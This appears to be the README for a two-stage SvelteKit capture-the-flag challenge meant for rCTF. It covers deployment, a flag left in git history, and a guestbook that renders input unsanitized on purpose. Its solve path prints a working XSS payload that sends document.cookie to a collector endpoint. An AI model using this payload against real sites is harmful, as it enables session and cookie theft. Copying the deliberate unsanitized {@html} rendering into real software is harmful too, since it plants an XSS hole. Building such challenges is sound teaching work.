# pandoc-notes — SvelteKit XSS challenge (rCTF-ready)

Two flags, two skill levels:
- **Stage 1** — no exploit needed, sitting in git history.
- **Stage 2** — real DOM XSS: the guestbook renders your note (and the
  `?name=` query param) with `{@html}`, unsanitized. Get the admin bot to
  run your payload and steal its cookie.

## Structure

```
src/
  routes/
    +page.svelte           the vulnerable guestbook UI
    api/report/+server.js  the "admin bot" — headless Chrome, visits a
                            submitted URL, holds the real flag cookie
    api/log/+server.js     collector — exfil lands here, solvers poll it
rctf-challenge.yaml         challenge metadata to import into rCTF
.env.example                env vars to set in Vercel (not committed)
.env.local.bak               <- Stage 1: commit this, then remove it (see below)
```

## Deploy to Vercel

```bash
npm install
vercel --prod
```

In Vercel → Settings → Environment Variables, set:
- `STAGE2_FLAG` — your real flag
- `CHALLENGE_HOST` — your deployed domain (e.g. `pandoc-notes.vercel.app`),
  so `/api/report` only ever visits your own site, never an arbitrary
  attacker-supplied host (open SSRF prevention)

## Register in rCTF — two chained challenges

Import both, in order:
1. **`rctf-challenge-stage1.yaml`** — "the leak." Points at the GitHub
   repo. Solving it gets the Stage 1 flag.
2. **`rctf-challenge-stage2.yaml`** — "the bot." Set its requirement/lock
   to Stage 1's challenge id (field name depends on your rCTF version —
   `requirements`, `unlocks_after`, or the admin panel's Requirements
   dropdown). Its description — which reveals the Vercel URL — only
   becomes visible once Stage 1 is solved. This is how "solve stage 1 to
   unlock stage 2" works natively, no custom redirect page needed.

Fill in your real GitHub repo URL, Vercel URL, and real flags in both
files before importing — keep the actual flag values only in rCTF's
database, never committed here.

## The GitHub repo (Stage 1)

Push a plain, boring-looking repo (this project is fine as-is) containing:
- `xss` — a file that pretends the repo has nothing to do with XSS, and
  nudges toward checking history instead of the current files.
- `.env.local.bak` — commit it, then `git rm` it (see below). The flag
  only survives in the commit history.

## Setting up Stage 1 (git-history flag)

```bash
git init
git add .env.local.bak
git commit -m "oops added local env by accident"
git rm .env.local.bak
git commit -m "remove accidental file"
git remote add origin https://github.com/<you>/<repo>.git
git push -u origin main
```

The flag only exists in the repo's commit history now — findable via the
**Commits** tab or `git log -p`, not present on `main`.

## Solve path (Stage 2)

1. Notice `{@html entry}` / `?name=` is rendered unsanitized.
2. Craft a payload, e.g.:
   `<img src=x onerror="fetch('https://YOUR_DEPLOY.vercel.app/api/log?c='+document.cookie)">`
3. Put it in the page's own "send to bot" form (calls `/api/report`
   directly — no `curl` needed) with a URL like
   `https://YOUR_DEPLOY.vercel.app/?name=<payload>`.
4. Poll `/api/log?read=1` — the stolen `flag=RCTF{...}` cookie appears in
   the response.

## Credit

Made by **Akrist** — [github.com/REPLACE_WITH_YOUR_GITHUB](https://github.com/REPLACE_WITH_YOUR_GITHUB)
